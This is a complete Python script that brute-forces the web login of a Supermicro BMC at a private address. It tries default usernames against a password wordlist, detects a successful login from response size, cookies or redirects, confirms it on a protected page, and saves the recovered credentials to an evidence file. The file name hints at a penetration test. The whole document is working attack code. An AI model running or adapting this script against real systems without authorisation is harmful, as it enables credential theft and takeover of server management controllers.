#!/usr/bin/env python3
"""
Supermicro BMC Web Login Brute Force
Target: 10.0.0.5
Username: ADMIN (Supermicro default)
"""

import requests
import time
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TARGET = "https://10.0.0.5"
LOGIN_URL = f"{TARGET}/cgi/login.cgi"
WORDLIST = "./bmc_wordlist.txt"

# Supermicro BMC default username
USERNAMES = ["ADMIN", "admin"]

# Load wordlist
with open(WORDLIST, 'r') as f:
    passwords = [line.strip() for line in f if line.strip()]

total = len(passwords) * len(USERNAMES)

print("=" * 60)
print("  SUPERMICRO BMC WEB BRUTE FORCE")
print(f"  Target:    {LOGIN_URL}")
print(f"  Users:     {', '.join(USERNAMES)}")
print(f"  Passwords: {len(passwords)}")
print(f"  Total:     {total} combinations")
print(f"  Est. time: ~{total * 1.7 / 60:.0f} minutes")
print("=" * 60)

session = requests.Session()
start_time = time.time()
attempt = 0

for username in USERNAMES:
    print(f"\n[*] Testing username: '{username}'")

    for i, password in enumerate(passwords):
        attempt += 1
        elapsed = time.time() - start_time
        rate = attempt / max(elapsed, 1)

        try:
            resp = session.post(
                LOGIN_URL,
                data={"name": username, "pwd": password},
                verify=False,
                timeout=15,
                allow_redirects=False
            )

            # Check for successful login indicators:
            # 1. Session cookie set (SID)
            # 2. Redirect to dashboard
            # 3. Different response size
            # 4. Response contains dashboard/menu content

            has_cookie = 'SID' in resp.cookies or 'QSESSIONID' in resp.cookies or len(resp.cookies) > 0
            is_redirect = resp.status_code in [301, 302, 303]
            resp_size = len(resp.text)

            # Supermicro BMC sets a SID cookie on successful login
            # Failed login returns 381 bytes with no cookies
            if has_cookie or is_redirect or resp_size != 381:
                print(f"\n\n{'!'*60}")
                print(f"  [+] POSSIBLE HIT!")
                print(f"  Username:    {username}")
                print(f"  Password:    {password}")
                print(f"  HTTP Status: {resp.status_code}")
                print(f"  Resp Size:   {resp_size} bytes (normal fail=381)")
                print(f"  Cookies:     {dict(resp.cookies)}")
                print(f"  Attempt:     {attempt}/{total}")
                print(f"  Time:        {elapsed:.1f}s")
                print(f"{'!'*60}")

                # Verify by trying to access a protected page
                verify = session.get(
                    f"{TARGET}/cgi/url_redirect.cgi?url_name=topmenu&url_type=yes",
                    verify=False,
                    timeout=10
                )
                if 'logout' in verify.text.lower() or 'dashboard' in verify.text.lower() or len(verify.text) > 1000:
                    print(f"\n  [+] LOGIN CONFIRMED! Dashboard accessible!")
                    print(f"  Verify page: {len(verify.text)} bytes")

                    # Save credentials
                    with open('evidence/17_bmc_creds.txt', 'w') as f:
                        f.write(f"BMC LOGIN SUCCESS\n")
                        f.write(f"Target: {TARGET}\n")
                        f.write(f"Username: {username}\n")
                        f.write(f"Password: {password}\n")
                        f.write(f"Time: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                        f.write(f"Attempts: {attempt}\n")
                    sys.exit(0)
                else:
                    print(f"  [?] Different response but dashboard not confirmed")
                    print(f"  Verify page: {len(verify.text)} bytes")

            # Progress
            if attempt % 10 == 0:
                remaining = (total - attempt) / max(rate, 0.1)
                print(f"  [{attempt:4d}/{total}] {username}:{password:20s} | "
                      f"{rate:.1f}/s | ETA: {remaining/60:.1f}min", end='\r')

        except requests.exceptions.ConnectionError:
            print(f"\n  [!] Connection error at attempt {attempt} — waiting 10s")
            time.sleep(10)
        except requests.exceptions.Timeout:
            print(f"\n  [!] Timeout at attempt {attempt} — waiting 5s")
            time.sleep(5)

elapsed = time.time() - start_time
print(f"\n\n{'='*60}")
print(f"  BRUTE FORCE COMPLETE — NO VALID CREDENTIALS FOUND")
print(f"  Attempts: {attempt}")
print(f"  Time:     {elapsed:.1f}s ({elapsed/60:.1f} min)")
print(f"  Rate:     {attempt/max(elapsed,1):.1f} attempts/sec")
print(f"{'='*60}")
